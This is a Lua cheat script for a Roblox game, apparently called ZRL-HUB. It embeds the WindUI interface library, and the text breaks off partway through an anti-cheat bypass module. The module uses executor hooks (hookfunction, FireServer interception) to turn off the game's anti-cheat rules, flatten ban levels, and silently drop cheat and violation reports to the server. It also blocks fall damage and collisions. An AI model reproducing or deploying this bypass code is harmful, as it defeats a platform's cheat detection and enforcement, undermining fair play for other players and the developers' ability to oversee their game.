PaddingLeft=UDim.new(0,M.TextPadding/2),
PaddingRight=UDim.new(0,M.TextPadding/2),
PaddingBottom=UDim.new(0,M.TextPadding/2),
}),
})
end

local R=ao("UIListLayout",{
Padding=UDim.new(0,6),
FillDirection="Horizontal",
HorizontalAlignment="Center",
HorizontalFlex="Fill",
})

local S=ao("Frame",{
Size=UDim2.new(1,0,0,36),
AutomaticSize="None",
BackgroundTransparency=1,
Parent=N.UIElements.Main,
LayoutOrder=4,
},{
R,






})

local T={}

for U,V in next,M.Buttons do
local W=
ar(V.Title,V.Icon,V.Callback,V.Variant,S,N,true)
table.insert(T,W)
W.Size=UDim2.new(1,0,1,0)
end





















































N:Open()

return N
end

local J=false

aw:CreateTopbarButton("Close","x",function()
if not J then
if not aw.IgnoreAlerts then
J=true

aw:Dialog{

Title="Close Window",
Content="Do you want to close this window? You will not be able to open it again.",
Buttons={
{
Title="Cancel",

Callback=function()
J=false
end,
Variant="Secondary",
},
{
Title="Close Window",

Callback=function()
J=false
aw:Destroy()
end,
Variant="Primary",
},
},
}
else
aw:Destroy()
end
end
end,(aw.Topbar.ButtonsType=="Default"and 999 or 997),nil,Color3.fromHex"#F4695F")

function aw.Tag(L,M)
if aw.UIElements.Main.Main.Topbar.Center.Visible==false then
aw.UIElements.Main.Main.Topbar.Center.Visible=true
end
M.Window=aw
return at:New(M,aw.UIElements.Main.Main.Topbar.Center.Holder)
end

local L=av.WindUI.GenerateGUID()

local function startResizing(M)
if aw.CanResize then
isResizing=true
aA.Active=true
initialSize=aw.UIElements.Main.Size
initialInputPosition=M.Position


ap(az.ImageLabel,0.1,{ImageTransparency=0.35}):Play()

an.AddSignal(M.Changed,function()
if M.UserInputState==Enum.UserInputState.End then
if av.WindUI.CurrentInput and av.WindUI.CurrentInput~=L then
return
end

av.WindUI.CurrentInput=nil

isResizing=false
aA.Active=false


ap(az.ImageLabel,0.17,{ImageTransparency=0.8}):Play()
end
end)
end
end

an.AddSignal(az.InputBegan,function(M)
if
M.UserInputType==Enum.UserInputType.MouseButton1
or M.UserInputType==Enum.UserInputType.Touch
then
if av.WindUI.CurrentInput and av.WindUI.CurrentInput~=L then
return
end
av.WindUI.CurrentInput=L

if aw.CanResize then
startResizing(M)
end
end
end)

an.AddSignal(af.InputChanged,function(M)
if
M.UserInputType==Enum.UserInputType.MouseMovement
or M.UserInputType==Enum.UserInputType.Touch
then
if isResizing and aw.CanResize then
local N=M.Position-initialInputPosition
local O=UDim2.new(0,initialSize.X.Offset+N.X*2,0,initialSize.Y.Offset+N.Y*2)

O=UDim2.new(
O.X.Scale,
math.clamp(O.X.Offset,aw.MinSize.X,aw.MaxSize.X),
O.Y.Scale,
math.clamp(O.Y.Offset,aw.MinSize.Y,aw.MaxSize.Y)
)

ap(aw.UIElements.Main,0.08,{
Size=O,
},Enum.EasingStyle.Quad,Enum.EasingDirection.Out):Play()

aw.Size=O
end
end
end)

an.AddSignal(az.MouseEnter,function()
if av.WindUI.CurrentInput and av.WindUI.CurrentInput~=L then
return
end
if not isResizing then
ap(az.ImageLabel,0.1,{ImageTransparency=0.35}):Play()
end
end)
an.AddSignal(az.MouseLeave,function()
if av.WindUI.CurrentInput and av.WindUI.CurrentInput~=L then
return
end
if not isResizing then
ap(az.ImageLabel,0.17,{ImageTransparency=0.8}):Play()
end
end)



local M=0
local N=0.4
local O
local P=0

function onDoubleClick()
aw:SetToTheCenter()
end

an.AddSignal(r.Frame.MouseButton1Up,function()
local Q=tick()
local R=aw.Position

P=P+1

if P==1 then
M=Q
O=R

task.spawn(function()
task.wait(N)
if P==1 then
P=0
O=nil
end
end)
elseif P==2 then
if Q-M<=N and R==O then
onDoubleClick()
end

P=0
O=nil
M=0
else
P=1
M=Q
O=R
end
end)



if not aw.HideSearchBar then
local Q=a.load'ad'
local R=false





















local S=aq("Search","search",aw.UIElements.SideBarContainer,true)
S.Size=UDim2.new(1,-aw.UIPadding/2,0,39)
S.Position=UDim2.new(0,aw.UIPadding/2,0,0)

an.AddSignal(S.MouseButton1Click,function()
if R then
return
end

Q.new(aw.TabModule,aw.UIElements.Main,function()

R=false
if aw.Resizable then
aw.CanResize=true
end

ap(aB,0.1,{ImageTransparency=1}):Play()
aB.Active=false
end)
ap(aB,0.1,{ImageTransparency=0.65}):Play()
aB.Active=true

R=true
aw.CanResize=false
end)
end



function aw.DisableTopbarButtons(Q,R)
for S,T in next,R do
for U,V in next,aw.TopBarButtons do
if V.Name==T then
V.Object.Visible=false
end
end
end
end



























return aw
end end end

local aa={
Window=nil,
Theme=nil,
Creator=a.load'd',
LocalizationModule=a.load'e',
NotificationModule=a.load'f',
Themes=nil,
Transparent=false,

TransparencyValue=0.15,

UIScale=1,

ConfigManager=nil,
Version="0.0.0",

Services=a.load'k',

OnThemeChangeFunction=nil,

cloneref=nil,
UIScaleObj=nil,

CreateWindow=nil,

CurrentInput=nil,
}

local af=(cloneref or clonereference or function(af)
return af
end)

aa.cloneref=af

local ai=af(game:GetService"HttpService")
local ak=af(game:GetService"Players")
local al=af(game:GetService"CoreGui")
local am=af(game:GetService"RunService")
local an=af(game:GetService"UserInputService")

function aa.GenerateGUID()
return ai:GenerateGUID(false)
end

local ao=aa.GenerateGUID()

an.InputBegan:Connect(function(ap,aq)




task.defer(function()
if
ap.UserInputType==Enum.UserInputType.MouseButton1
or ap.UserInputType==Enum.UserInputType.Touch
then
if aa.CurrentInput and aa.CurrentInput~=ao then
return
end

aa.CurrentInput=ao


end
end)
end)
an.InputEnded:Connect(function(ap,aq)
if ap.UserInputType==Enum.UserInputType.MouseButton1 or ap.UserInputType==Enum.UserInputType.Touch then
if aa.CurrentInput and aa.CurrentInput~=ao then
return
end

aa.CurrentInput=nil
end
end)

local ap=ak.LocalPlayer or nil

local aq=ai:JSONDecode(a.load'l')
if aq then
aa.Version=aq.version
end

local ar=a.load'p'

local as=aa.Creator

local at=as.New




local au=a.load't'

local av=protectgui or(syn and syn.protect_gui)or function()end

local aw=gethui and gethui()or(al or ap:WaitForChild"PlayerGui")

local ax=at("UIScale",{
Scale=aa.UIScale,
})

aa.UIScaleObj=ax

aa.ScreenGui=at("ScreenGui",{
Name="WindUI",
Parent=aw,
IgnoreGuiInset=true,
ScreenInsets="None",
DisplayOrder=-99999,
},{

at("Folder",{
Name="Window",
}),






at("Folder",{
Name="KeySystem",
}),
at("Folder",{
Name="Popups",
}),
at("Folder",{
Name="ToolTips",
}),
})

aa.NotificationGui=at("ScreenGui",{
Name="WindUI/Notifications",
Parent=aw,
IgnoreGuiInset=true,
})
aa.DropdownGui=at("ScreenGui",{
Name="WindUI/Dropdowns",
Parent=aw,
IgnoreGuiInset=true,
})
aa.TooltipGui=at("ScreenGui",{
Name="WindUI/Tooltips",
Parent=aw,
IgnoreGuiInset=true,
})
av(aa.ScreenGui)
av(aa.NotificationGui)
av(aa.DropdownGui)
av(aa.TooltipGui)

as.Init(aa)

function aa.SetParent(ay,az)
if aa.ScreenGui then
aa.ScreenGui.Parent=az
end
if aa.NotificationGui then
aa.NotificationGui.Parent=az
end
if aa.DropdownGui then
aa.DropdownGui.Parent=az
end
if aa.TooltipGui then
aa.TooltipGui.Parent=az
end
end
math.clamp(aa.TransparencyValue,0,1)

local ay=aa.NotificationModule.Init(aa.NotificationGui)

function aa.Notify(az,aA)
aA.Holder=ay.Frame
aA.Window=aa.Window

return aa.NotificationModule.New(aA)
end

function aa.SetNotificationLower(az,aA)
ay.SetLower(aA)
end

function aa.SetFont(az,aA)
as.UpdateFont(aA)
end

function aa.OnThemeChange(az,aA)
aa.OnThemeChangeFunction=aA
end

function aa.AddTheme(az,aA)
aa.Themes[aA.Name]=aA
return aA
end

function aa.SetTheme(az,aA)
if aa.Themes[aA]then
aa.Theme=aa.Themes[aA]
as.SetTheme(aa.Themes[aA])

if aa.OnThemeChangeFunction then
aa.OnThemeChangeFunction(aA)
end

return aa.Themes[aA]
end
return nil
end

function aa.GetThemes(az)
return aa.Themes
end
function aa.GetCurrentTheme(az)
return aa.Theme.Name
end
function aa.GetTransparency(az)
return aa.Transparent or false
end
function aa.GetWindowSize(az)
return aa.Window.UIElements.Main.Size
end
function aa.Localization(az,aA)
return aa.LocalizationModule:New(aA,as)
end

function aa.SetLanguage(az,aA)
if as.Localization then
return as.SetLanguage(aA)
end
return false
end

function aa.ToggleAcrylic(az,aA)
if aa.Window and aa.Window.AcrylicPaint and aa.Window.AcrylicPaint.Model then
aa.Window.Acrylic=aA
aa.Window.AcrylicPaint.Model.Transparency=aA and 0.98 or 1
if aA then
au.Enable()
else
au.Disable()
end
end
end

function aa.Gradient(az,aA,aB)
local b={}
local d={}

for f,g in next,aA do
local h=tonumber(f)
if h then
h=math.clamp(h/100,0,1)

local i=g.Color
if typeof(i)=="string"and string.sub(i,1,1)=="#"then
i=Color3.fromHex(i)
end

local l=g.Transparency or 0

table.insert(b,ColorSequenceKeypoint.new(h,i))
table.insert(d,NumberSequenceKeypoint.new(h,l))
end
end

table.sort(b,function(f,g)
return f.Time<g.Time
end)
table.sort(d,function(f,g)
return f.Time<g.Time
end)

if#b<2 then
table.insert(b,ColorSequenceKeypoint.new(1,b[1].Value))
table.insert(d,NumberSequenceKeypoint.new(1,d[1].Value))
end

local f={
Color=ColorSequence.new(b),
Transparency=NumberSequence.new(d),
}

if aB then
for g,h in pairs(aB)do
f[g]=h
end
end

return f
end

function aa.Popup(az,aA)
aA.WindUI=aa
return a.load'u'.new(aA,aa.ScreenGui.Popups)
end

aa.Themes=a.load'v'(aa,as)

as.Themes=aa.Themes

aa:SetTheme"Dark"
aa:SetLanguage(as.Language)

function aa.CreateWindow(az,aA)
local aB=a.load'ae'

if not am:IsStudio()and writefile then
if not isfolder"WindUI"then
makefolder"WindUI"
end
if aA.Folder then
makefolder(aA.Folder)
else
makefolder(aA.Title)
end
end

aA.WindUI=aa
aA.Window=aa.Window
aA.Parent=aa.ScreenGui.Window

if aa.Window then
warn"You cannot create more than one window"
return
end

local b=true

local d=aa.Themes[aA.Theme or"Dark"]


as.SetTheme(d)

local f=gethwid or function()
return ak.LocalPlayer.UserId
end

local g=f()

if aA.KeySystem then
b=false

local function loadKeysystem()
ar.new(aA,g,function(h)
b=h
end)
end

local h=(aA.Folder or"Temp").."/"..g..".key"

if aA.KeySystem.KeyValidator then
if aA.KeySystem.SaveKey and isfile(h)then
local i=readfile(h)
local l=aA.KeySystem.KeyValidator(i)

if l then
b=true
else
loadKeysystem()
end
else
loadKeysystem()
end
elseif not aA.KeySystem.API then
if aA.KeySystem.SaveKey and isfile(h)then
local i=readfile(h)
local l=(type(aA.KeySystem.Key)=="table")and table.find(aA.KeySystem.Key,i)
or tostring(aA.KeySystem.Key)==tostring(i)

if l then
b=true
else
loadKeysystem()
end
else
loadKeysystem()
end
else
if isfile(h)then
local i=readfile(h)
local l=false

for m,p in next,aA.KeySystem.API do
local r=aa.Services[p.Type]
if r then
local u={}
for v,x in next,r.Args do
table.insert(u,p[x])
end

local v=r.New(table.unpack(u))
local x=v.Verify(i)
if x then
l=true
break
end
end
end

b=l
if not l then
loadKeysystem()
end
else
loadKeysystem()
end
end

repeat
task.wait()
until b
end

local h=aB(aA)

aa.Transparent=aA.Transparent
aa.Window=h

if aA.Acrylic then
au.init()
end













return h
end

return aa
]==]

local RAW_WINDUI
do
    local ok, mod = pcall(function()
        local chunk = loadstring(WINDUI_SRC)
        if not chunk then error("windui compile fail") end
        return chunk()
    end)
    if ok and type(mod) == "table" and mod.CreateWindow then RAW_WINDUI = mod end
end
if not RAW_WINDUI then
    warn("[ZRL-HUB] WindUI 加载失败")
    return
end

function buildWindUIAdapter(mod)
    local function wrapSection(sec, tab)
        if not sec then return nil end
        local s = {}
        local function elem(name, cfg)
            local ok, res = pcall(function() return sec[name](sec, cfg) end)
            if ok then return res end
            if tab then
                local ok2, res2 = pcall(function() return tab[name](tab, cfg) end)
                if ok2 then return res2 end
                warn("[ZRL] "..name.." failed: "..tostring(res2))
            else
                warn("[ZRL] "..name.." failed: "..tostring(res))
            end
            return nil
        end
        function s:AddToggle(t)
            return elem("Toggle", { Title = t[1], Default = t[2] and true or false, Value = t[2] and true or false,
                Callback = function(v) if t[3] then pcall(t[3], v and true or false) end end })
        end
        function s:AddSlider(t)
            local out = { Value = t[4] }
            function out:Get() return out.Value end
            local step = (t[4] % 1 ~= 0 or t[2] % 1 ~= 0) and 0.1 or 1
            local obj = elem("Slider", { Title = t[1], Step = step,
                Value = { Min = t[2], Max = t[3], Default = t[4] },
                Callback = function(v) out.Value = v if t[5] then pcall(t[5], v) end end })
            function out:Set(v) out.Value = v pcall(function() obj:Set(v) end) end
            return out
        end
        function s:AddDropdown(t)
            local function norm(v)
                if t.Multi then
                    if type(v) ~= "table" then v = { v } end
                    return v
                end
                if type(v) == "table" then v = v[1] end
                return v
            end
            local out = { Value = norm(t.Default) }
            local def = t.Multi and (type(t.Default) == "table" and t.Default or { t.Default }) or t.Default
            local obj = elem("Dropdown", { Title = t.Name, Values = t.Options, Value = def,
                Multi = t.Multi and true or false, AllowNone = true,
                Callback = function(v) out.Value = norm(v) if t.Callback then pcall(t.Callback, out.Value) end end })
            function out:Set(v)
                out.Value = norm(v)
                pcall(function()
                    if obj.Select then obj:Select(v) elseif obj.Set then obj:Set(v) end
                end)
            end
            function out:Refresh(options, keep)
                pcall(function()
                    if obj.Refresh then
                        obj.Values = options
                        obj:Refresh(options)
                    end
                end)
            end
            function out:Get() return out.Value end
            return out
        end
        function s:AddButton(t)
            return elem("Button", { Title = t[1], Desc = t[2], Callback = function() if t[3] then pcall(t[3]) end end })
        end
        function s:AddInput(t)
            local out = elem("Input", { Title = t[1], Placeholder = t[2], Value = t[3],
                Callback = function(v) if t[4] then pcall(t[4], v) end end })
            if out then
                function out:Get() return out.Value end
            end
            return out
        end
        function s:AddParagraph(t)
            return elem("Paragraph", { Title = t[1], Desc = t[2], Content = t[2] })
        end
        function s:AddKeybind(t)
            local kb = t[2]
            return elem("Keybind", { Title = t[1], Value = tostring(kb and kb.Name or "F"),
                Callback = function(v) if t[3] then pcall(t[3], v) end end })
        end
        function s:Divider()
            pcall(function()
                if sec.Divider then sec:Divider()
                elseif tab and tab.Divider then tab:Divider() end
            end)
        end
        function s:AddSeparator() return s:Divider() end
        return setmetatable(s, { __index = sec })
    end
    local function wrapTab(tab)
        if not tab then return nil end
        local t = {}
        function t:AddSection(name)
            local ok, sec = pcall(function() return tab:Section({ Title = name }) end)
            if not ok or not sec then ok, sec = pcall(function() return tab:Section({ Title = name, Opened = true }) end) end
            if not ok or not sec then warn("[ZRL] Section failed: "..tostring(sec)) return nil end
            return wrapSection(sec, tab)
        end
        return setmetatable(t, { __index = tab })
    end
    local function wrapWindow(w)
        local wt = setmetatable({}, { __index = w })
        function wt:AddTab(a)
            local icon = (type(a) == "table" and type(a[2]) == "string" and a[2] ~= "") and a[2] or "bird"
            local ok, tab = pcall(function() return w:Tab({ Title = a[1], Icon = icon }) end)
            if not ok or not tab then ok, tab = pcall(function() return w:Tab({ Title = a[1] }) end) end
            if not ok or not tab then warn("[ZRL] Tab failed: "..tostring(tab)) return nil end
            return wrapTab(tab)
        end
        function wt:Section(cfg) return wrapSection(w:Section(cfg)) end
        function wt:ToggleCustomCursor() end
        function wt:SetDPIScale(v) pcall(function() w:SetUIScale(v) end) end
        function wt:SetBackground(v) pcall(function() w:SetBackgroundImage(v) end) end
        function wt:ClearBackground() pcall(function() w:SetBackgroundImage("") end) end
        function wt:SetProfileRainbow() end
        function wt:SetProfileSize() end
        function wt:SetToggleKey() end
        function wt:SetBackgroundTransparency(v) pcall(function() w:SetBackgroundImageTransparency(v) end) end
        function wt:Tag(cfg)
            local ok, t = pcall(function() return w:Tag(cfg) end)
            if not ok or type(t) ~= "table" then
                return setmetatable({}, {__index = function() return function() end end})
            end
            return setmetatable({
                SetTitle = function(_, s) pcall(function() if t.SetTitle then t:SetTitle(s) elseif t.Set then t:Set(s) end end) end,
            }, {__index = t})
        end
        local tags = {}
        function tags:AddDynamic(name, getter, interval, icon)
            local ok, tag = pcall(function() return w:Tag({ Title = name, Icon = icon }) end)
            if not ok or not tag then return nil end
            task.spawn(function()
                while task.wait(interval or 0.5) do
                    pcall(function() tag:SetTitle(name .. ": " .. tostring(getter())) end)
                end
            end)
            return tag
        end
        wt.Tags = tags
        pcall(function() wt.Parent = mod.ScreenGui or w.Parent end)
        return wt
    end
    local root = setmetatable({}, { __index = mod })
    function root:Notify(o)
        o = o or {}
        pcall(function()
            mod:Notify{ Title = o.Title or "提示", Content = o.Content or "", Duration = o.Duration or 2, Icon = o.Icon }
        end)
    end
    root.SetNotifySide = function() end
    function root:SetNotification(o)
        o = o or {}
        pcall(function()
            mod:Notify{ Title = o.Content or "提示", Content = o.Content or "", Duration = o.Duration or 2 }
        end)
    end
    local cachedWindow = nil
    function root:CreateWindow(opts)
        if cachedWindow then return cachedWindow end
        opts = opts or {}
        local o = {}
        for k, v in next, opts do o[k] = v end
        if type(o.Icon) == "string" then o.Icon = o.Icon:gsub("^lucide:", "") end
        if not o.Theme then o.Theme = "Dark" end
        cachedWindow = wrapWindow(mod:CreateWindow(o))
        return cachedWindow
    end
    root.AddSeparator = function() end
    root.SetTheme = function(self, name) pcall(function() mod:SetTheme(name) end) end
    root.GetThemes = function() return mod:GetThemes() end
    return root
end
local WindUI = buildWindUIAdapter(RAW_WINDUI)

local function safe(tag, fn, ...)
    local ok, r = pcall(fn, ...)
    if not ok then warn("[ZRL-HUB] " .. tostring(tag) .. " 失败: " .. tostring(r)) end
    return r
end

local ZRL = (function()
    local urls = {
        "https://raw.githubusercontent.com/longjiajiang757/XJhub/main/zrl_bg2.jpg",
        "https://cdn.jsdelivr.net/gh/longjiajiang757/XJhub@main/zrl_bg2.jpg",
    }
    local function localAsset(url)
        if type(url) ~= "string" or #url < 4 then return nil end
        local head = string.sub(url, 1, 12)
        if head == "rbxassetid://" or string.sub(url, 1, 11) == "rbxasset://" or string.sub(url, 1, 9) == "rbxtemp://" then return url end
        if type(getcustomasset) ~= "function" or type(writefile) ~= "function" then return nil end
        local h = 0
        for i = 1, #url do h = (h * 31 + string.byte(url, i)) % 1000000007 end
        local name = "zrl_bg_" .. tostring(h) .. ".img"
        if type(isfile) == "function" and isfile(name) then
            local okc, cached = pcall(getcustomasset, name)
            if okc and type(cached) == "string" then return cached end
        end
        local okd, data = pcall(function() return game:HttpGet(url) end)
        if not okd or type(data) ~= "string" or #data < 512 then return nil end
        pcall(writefile, name, data)
        local okn, asset = pcall(getcustomasset, name)
        if okn and type(asset) == "string" then return asset end
        return nil
    end
    local bg = localAsset(urls[1]) or localAsset(urls[2]) or urls[1]
    return { bg = bg, bgUrl = urls[1], transparency = 0.35, dim = 0.45, sizeIdx = 2, petals = true }
end)()

local MOBILE = (function()
    local ok, UIS = pcall(function() return game:GetService("UserInputService") end)
    return ok and UIS.TouchEnabled and not UIS.KeyboardEnabled or false
end)()

local Window = safe("window", function()
    return WindUI:CreateWindow({
        Title = "ZRL-HUB",
        Icon = "home",
        Author = "猪肉",
        Folder = "ZRL-HUB",
        Size = UDim2.fromOffset(MOBILE and 440 or 560, MOBILE and 330 or 420),
        MinSize = Vector2.new(360, 300),
        MaxSize = Vector2.new(900, 640),
        Transparent = true,
        Theme = "Dark",
        HideSearchBar = false,
        ScrollBarEnabled = false,
        SideBarWidth = MOBILE and 105 or 130,
        Acrylic = false,
        User = { Enabled = false, Anonymous = false },
        Background = ZRL.bg,
        BackgroundImageTransparency = 0.35,
    })
end)
if not Window then
    warn("[ZRL-HUB] 窗口创建失败")
    return
end
_G["ZRL-HUB"] = { library = WindUI, window = Window, store = {} }
ZRL.closeAll = function()
    pcall(function() Window:Destroy() end)
end


if not la_exists then
    la_is_premium = true
    la_executions = 0
    la_script_name = "ZRL-HUB"
    la_supports_sessions = false
    la_is_ad_key = false
    la_seconds_left = nil
    la_discord_id = nil
    la_user_note = nil
    la_discord_name = "N/A"
    la_discord_display_name = "N/A"
    la_discord_avatar = nil
    la_discord_banner = nil
    la_discord_profile_color = nil
end
genv = (getgenv and getgenv()) or _G
local function __d64(s)
    local m, o, buf, bi = {}, {}, {}, 0
    local C = "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/"
    for i = 1, 64 do m[string.byte(C, i)] = i - 1 end
    for i = 1, #s do
        local c = string.byte(s, i)
        if c == 61 then break end
        local v = m[c]
        if v then
            bi = bi + 1
            buf[bi] = v
            if bi == 4 then
                o[#o + 1] = string.char(buf[1] * 4 + math.floor(buf[2] / 16), (buf[2] % 16) * 16 + math.floor(buf[3] / 4), (buf[3] % 4) * 64 + buf[4])
                bi = 0
            end
        end
    end
    if bi == 2 then
        o[#o + 1] = string.char(buf[1] * 4 + math.floor(buf[2] / 16))
    elseif bi == 3 then
        o[#o + 1] = string.char(buf[1] * 4 + math.floor(buf[2] / 16), (buf[2] % 16) * 16 + math.floor(buf[3] / 4))
    end
    return table.concat(o)
end
local print = function() end
local function __bootTylox()
    local __mod = function()
        local Tylox = {
            Enabled = true, BlockReports = true, TagUIATC = false,
            RulesOverride = true, SafeTeleport = true, GuardCheckpoint = true,
            NoFallDamage = true, LaserImmune = false, BlockVehicleCollision = true,
            BlockPrisonPull = false, PivotBypass = false, CombatBlock = false,
            MaxCPStudsPerSec = 240, TagInterval = 10, SelfCheckGap = 20,
            RulesDone = false, Started = false, WatchdogGen = 0,
            probeState = {}, Orig = {}, Tagged = false,
            EnableDebugHook = false, EnableHttpHook = false, EnableSetFenvHook = false,
            EnableFenvHook = false, EnableDescHook = false, EnableStudioHook = false,
            EnableNamecallHook = true,
            MoverClasses = {
                BodyPosition = true, BodyGyro = true, BodyAcceleration = true,
                BodyVelocity = true, BodyAngularVelocity = true, BodyForce = true,
                BodyThrust = true, RocketPropulsion = true, AlignPosition = true,
                AlignOrientation = true, LinearVelocity = true, AngularVelocity = true,
                VectorForce = true, Torque = true, LineForce = true,
            },
            DropVerbs = { miscB = true, violation = true, developmentLogs = true, developmentLogs3 = true },
            DropPatterns = { "^developmentLogs%d*$", "^violation$", "^miscB$", "^antiCheat", "^cheatLog", "^acLog" },
        }
        local hookfn = hookfunction
        local ncc = (type(newcclosure) == "function") and newcclosure or nil
        if type(hookfn) ~= "function" then hookfn = nil end
        local function getSvc(n) return game:GetService(n) end
        local function makeWrapper(f)
            if ncc then
                local ok, c = pcall(ncc, f)
                if ok and type(c) == "function" then return c end
            end
            return f
        end
        local function markOnce(key, fn)
            if Tylox.probeState[key] == true then return true end
            local ok, res = pcall(fn)
            if ok and res then
                Tylox.probeState[key] = true
                return true
            end
            Tylox.probeState[key] = "fail"
            return false
        end
        local function alreadyTried(key)
            return Tylox.probeState[key] == true or Tylox.probeState[key] == "fail"
        end

        local guards = setmetatable({}, { __mode = "k" })
        local function guardAcquire(name)
            local g = guards[name]
            if not g then
                g = { active = false, depth = 0, max = 8 }
                guards[name] = g
            end
            if g.active then
                g.depth = g.depth + 1
                if g.depth > g.max then
                    g.depth = 0
                    return nil, "overflow"
                end
                return nil, "reentrant"
            end
            g.active = true
            g.depth = 0
            return g, nil
        end
        local function guardRelease(g)
            if g then
                g.active = false
                g.depth = 0
            end
        end

        local function safeHook(name, body)
            return makeWrapper(function(...)
                local g, reason = guardAcquire(name)
                if not g then

                    if Tylox.Stat then
                        Tylox.Stat.reentrant = (Tylox.Stat.reentrant or 0) + 1
                    end

                    return body(nil, reason, ...)
                end
                local ok, a, b, c, d = pcall(body, g, nil, ...)
                guardRelease(g)
                if not ok then

                    return nil
                end
                return a, b, c, d
            end)
        end
        local function safeHookFallbackOnly(name, originalFn)

            return makeWrapper(function(...)
                local g, reason = guardAcquire(name)
                if not g then
                    if Tylox.Stat then
                        Tylox.Stat.reentrant = (Tylox.Stat.reentrant or 0) + 1
                    end
                    return originalFn(...)
                end
                local ok, a, b, c, d = pcall(originalFn, ...)
                guardRelease(g)
                if not ok then return nil end
                return a, b, c, d
            end)
        end

        local BAN_FIELDS = { "newAccount", "oldAccount", "priority", "default" }
        local function flattenNumber(node)
            if type(node) ~= "table" then return nil end
            for k, v in pairs(node) do
                if type(v) == "number" then node[k] = 1 end
            end
            for i = 1, #BAN_FIELDS do
                local f = BAN_FIELDS[i]
                if type(node[f]) ~= "number" then node[f] = 1 end
            end
            return node
        end
        local function copyDeep(src)
            local node = {}
            if type(src) == "table" then
                for k, v in pairs(src) do
                    node[k] = (type(v) == "table") and copyDeep(v) or v
                end
            end
            return node
        end
        function Tylox.HookGameRules()
            if not Tylox.Enabled or not Tylox.RulesOverride then return true end
            local rules = Tylox.GameRules
            if not rules then
                local ok, r = pcall(function()
                    return require(getSvc("ReplicatedStorage").Modules.GameRules)
                end)
                if not ok or type(r) ~= "table" then return false end
                rules = r
                Tylox.GameRules = rules
                Tylox.Orig.disableAntiCheat = rules.disableAntiCheat
                Tylox.Orig.antiCheat = rawget(rules, "antiCheat")
                Tylox.Orig.disableHacking = rules.disableHacking
                Tylox.Orig.reductionDays = rules.antiCheatLevelReductionTimeInDays
                Tylox.Orig.banLevels = copyDeep(rawget(rules, "antiCheatLevelsBanTime"))
                Tylox.Orig.startLevels = copyDeep(rawget(rules, "antiCheatTypeStartLevelBan"))
            end
            if Tylox.RulesDone and rules.disableAntiCheat == true then return true end
            local okw = pcall(function()
                rules.disableAntiCheat = true
                if rawget(rules, "antiCheat") ~= nil then rules.antiCheat = false end
                local bt = rawget(rules, "antiCheatLevelsBanTime")
                if type(bt) ~= "table" then
                    bt = {}
                    rules.antiCheatLevelsBanTime = bt
                end
                for i = 1, 4 do
                    local node = flattenNumber(copyDeep(bt[i]))
                    if not node and type(Tylox.Orig.banLevels) == "table" then
                        node = flattenNumber(copyDeep(Tylox.Orig.banLevels[i]))
                    end
                    if node then bt[i] = node end
                end
                local st = rawget(rules, "antiCheatTypeStartLevelBan")
                if type(st) ~= "table" then
                    st = {}
                    rules.antiCheatTypeStartLevelBan = st
                end
                for _, key in ipairs({ "lessReliable", "exploit" }) do
                    local node = flattenNumber(copyDeep(st[key]))
                    if not node and type(Tylox.Orig.startLevels) == "table" then
                        node = flattenNumber(copyDeep(Tylox.Orig.startLevels[key]))
                    end
                    if node then st[key] = node end
                end
                rules.antiCheatLevelReductionTimeInDays = 1
                if rawget(rules, "disableHacking") ~= nil then rules.disableHacking = false end
            end)
            if okw then Tylox.RulesDone = true end
            return okw
        end
        local AC_VERBS = {
            exploitDetected = true, violation = true, violations = true,
            report = true, reported = true, flag = true, flagged = true,
            anticheat = true, antiCheat = true, acReport = true,
            detected = true, suspicious = true, cheat = true, hacker = true,
            evidence = true, log = true, logEvent = true, audit = true,
            heartbeat = true, ping = true,
        }
        function Tylox.IsLaserDamage(...)
            local n = select("#", ...)
            if n < 1 then return false end
            local last = select(n, ...)
            return typeof(last) == "Instance" and last.Name == "_Laser"
        end
        function Tylox.MatchDropPattern(verb)
            for i = 1, #Tylox.DropPatterns do
                if string.match(verb, Tylox.DropPatterns[i]) then return true end
            end
            return false
        end
        function Tylox.ShouldDrop(verb)
            if not Tylox.Enabled or not Tylox.BlockReports then return false end
            if type(verb) ~= "string" then return false end
            return Tylox.DropVerbs[verb] or Tylox.MatchDropPattern(verb) or false
        end
        function Tylox.FilterCheckpoint(pos)
            if not Tylox.Enabled or typeof(pos) ~= "Vector3" then return nil end
            local now = os.clock()
            local last, lastT = Tylox.LastCPPos, Tylox.LastCPTime
            if not last or not lastT then
                Tylox.LastCPPos, Tylox.LastCPTime = pos, now
                return nil
            end
            local dt = now - lastT
            if dt <= 0 or dt > 120 then
                Tylox.LastCPPos, Tylox.LastCPTime = pos, now
                return nil
            end
            local delta = pos - last
            local dist = delta.Magnitude
            local cap = Tylox.MaxCPStudsPerSec * dt
            if dist <= cap or dist <= 0 then
                Tylox.LastCPPos, Tylox.LastCPTime = pos, now
                return nil
            end
            local clamped = last + delta.Unit * cap
            Tylox.LastCPPos, Tylox.LastCPTime = clamped, now
            return clamped
        end
        function Tylox.Filter(verb, ...)
            if not Tylox.Enabled then return nil end
            if type(verb) ~= "string" then return nil end
            if AC_VERBS[verb] then return "block" end
            if Tylox.NoFallDamage and verb == "takeDamage" then return "block" end
            if Tylox.LaserImmune and verb == "takeDamage" and Tylox.IsLaserDamage(...) then return "block" end
            if Tylox.BlockVehicleCollision and verb == "vehicle" and select(1, ...) == "collision" then return "block" end
            if Tylox.ShouldDrop(verb) then return "block" end
            if Tylox.GuardCheckpoint and verb == "charCheckpoint" then
                local out = Tylox.FilterCheckpoint(select(1, ...))
                if out == false then return "block" end
                if out ~= nil then return out end
            end
            return nil
        end

        local function hookRemoteFireServer(remote, label)
            if not remote or Tylox.Orig[label] then return Tylox.Orig[label] ~= nil end
            if not hookfn then return false end
            local orig = remote.FireServer
            if typeof(orig) ~= "function" then return false end
            local tramp = nil

            local h = safeHook("fireServer_" .. label, function(g, reason, self, verb, ...)
                if not g then

                    return tramp(self, verb, ...)
                end
                local r = Tylox.Filter(verb, ...)
                if r == "block" then return nil end
                if r ~= nil then return tramp(self, verb, r, ...) end
                return tramp(self, verb, ...)
            end)
            local okh, t = pcall(hookfn, orig, h)
            if not okh or typeof(t) ~= "function" then return false end
            tramp = t
            Tylox.Orig[label] = t
            return true
        end
        function Tylox.HookReports()
            if Tylox.probeState.reports then return true end
            local okR, remoteFolder = pcall(function()
                return getSvc("ReplicatedStorage"):FindFirstChild("Remote")
            end)
            if not okR or not remoteFolder then return false end
            local pe = remoteFolder:FindFirstChild("PlayerEvent")
            local pf = remoteFolder:FindFirstChild("PlayerFunc")
            Tylox.PlayerEvent = pe
            Tylox.PlayerFunc = pf
            local done = false
